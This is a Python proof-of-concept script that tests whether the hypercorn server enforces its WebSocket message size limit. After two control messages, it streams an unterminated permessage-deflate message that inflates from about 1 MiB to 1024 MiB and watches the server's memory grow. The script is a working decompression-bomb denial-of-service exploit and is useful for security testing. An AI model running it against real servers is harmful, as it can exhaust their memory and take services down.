#!/usr/bin/env python3
"""One WebSocket client against hypercorn's message size limit (websocket_max_message_size, 16 MiB by default).

Controls (must hold, else the run is invalid):
  C1  a small message is answered
  C2  a compressed message of 15 MiB, under the limit, is answered
Attack, on one new connection:
  A1  one compressed message that never ends: about 1 MiB on the wire, 1024 MiB when inflated
Exit 0: the server kept more than 256 MiB. Exit 1: the limit held. Exit 2: a control failed.
Python standard library only. Usage: attack.py <pid of hypercorn> [port]
"""
import os
import socket
import sys
import time
import zlib

PID, PORT = int(sys.argv[1]), int(sys.argv[2]) if len(sys.argv) > 2 else 8000
MIB = 2**20
COLOR = (sys.stdout.isatty() or os.environ.get("FORCE_COLOR")) and not os.environ.get("NO_COLOR")
WHO = {"client": "36", "leak": "97;41", "ok": "32"}


def say(who, msg):
    tag = f"[{who:7}]"
    print(f"\033[{WHO[who]}m{tag}\033[0m {msg}" if COLOR and who in WHO else f"{tag} {msg}", flush=True)


def server_mib():
    """Resident memory of hypercorn and its worker process."""
    pids, kb = [PID], 0
    for pid in pids:
        with open(f"/proc/{pid}/task/{pid}/children") as f:
            pids += map(int, f.read().split())
        with open(f"/proc/{pid}/status") as f:
            kb += int(f.read().split("VmRSS:")[1].split()[0])
    return kb / 1024


def connect():
    s = socket.create_connection(("127.0.0.1", PORT), timeout=30)
    s.sendall(b"GET / HTTP/1.1\r\nHost: lab\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
              b"Sec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
              b"Sec-WebSocket-Extensions: permessage-deflate\r\n\r\n")
    head = b""
    while not head.endswith(b"\r\n\r\n"):
        byte = s.recv(1)
        if not byte:
            raise ConnectionError("the server closed the connection during the handshake")
        head += byte
    if b" 101 " not in head or b"permessage-deflate" not in head.lower():
        raise ConnectionError(f"no compressed WebSocket: {head!r}")
    return s


def frame(payload, first, last):
    """A masked binary frame. The first one carries RSV1 (compressed), the last one FIN."""
    key, n = os.urandom(4), len(payload)
    mask = (key * (n // 4 + 1))[:n]
    masked = (int.from_bytes(payload, "big") ^ int.from_bytes(mask, "big")).to_bytes(n, "big")
    size = bytes([0x80 | n]) if n < 126 else bytes([0x80 | 126]) + n.to_bytes(2, "big")
    return bytes([(0x80 if last else 0) | (0x42 if first else 0)]) + size + key + masked


def zeros(mib):
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return b"".join(c.compress(bytes(MIB)) for _ in range(mib)) + c.flush(zlib.Z_SYNC_FLUSH)


def send(s, data, finish):
    """Sends data as one message. Returns the number of bytes the server let us send."""
    parts = [data[i:i + 65535] for i in range(0, len(data), 65535)]
    sent = 0
    for i, part in enumerate(parts):
        try:
            s.sendall(frame(part, i == 0, finish and i == len(parts) - 1))
        except (BrokenPipeError, ConnectionResetError):
            break
        sent += len(part)
    return sent


def after(s, seconds):
    """Reads what the server says for some seconds. Returns (close code or None, connection still open)."""
    s.settimeout(seconds)
    got = b""
    try:
        while chunk := s.recv(4096):
            got += chunk
        still_open = False
    except TimeoutError:
        still_open = True
    except ConnectionResetError:
        still_open = False
    code = int.from_bytes(got[2:4], "big") if got[:1] == b"\x88" else None
    return code, still_open


def control(name, data, size):
    s = connect()
    send(s, data, finish=True)
    reply = s.recv(200)  # one short frame; the server compresses it when RSV1 is set
    body = reply[2:]
    if reply[:1] and reply[0] & 0x40:
        body = zlib.decompressobj(-15).decompress(body + b"\x00\x00\xff\xff")
    answer = body.decode(errors="replace")
    s.close()
    say("control", f"{name} -> {answer!r}")
    if answer != f"got {size} bytes":
        raise ValueError("control failed")


def main():
    small = zlib.compressobj(9, zlib.DEFLATED, -15)
    control("C1 a message of 5 bytes", (small.compress(b"hello") + small.flush(zlib.Z_SYNC_FLUSH))[:-4], 5)
    control("C2 a compressed message of 15 MiB, under the limit", zeros(15)[:-4], 15 * MIB)
    time.sleep(2)

    data = zeros(1024)
    before = server_mib()
    say("client", f"A1 one message that never ends: {len(data) / MIB:.1f} MiB to send, 1024 MiB when inflated")
    s = connect()
    sent = send(s, data, finish=False)
    code, still_open = after(s, 5)
    grown = server_mib() - before
    state = "still OPEN" if still_open else "closed"
    leak = grown > 256
    say("leak" if leak else "ok", f"A1 sent {sent / MIB:.1f} MiB -> close code {code}, connection {state}, "
                                  f"server memory {before:.0f} -> {before + grown:.0f} MiB (+{grown:.0f})")
    print()
    if leak:
        say("leak", "LIMIT NOT ENFORCED: the server went on storing the message after it said 1009 (message too big)")
    else:
        if code != 1009 or still_open:
            raise ValueError("little memory was kept, but the connection was not closed with 1009")
        say("ok", "LIMIT ENFORCED: the server dropped the message and closed the connection")
    return 0 if leak else 1


if __name__ == "__main__":
    try:
        result = main()
    except Exception as e:  # anything unexpected is "invalid run", never "the limit held"
        print(f"[!] {type(e).__name__}: {e}")
        result = 2
    sys.exit(result)
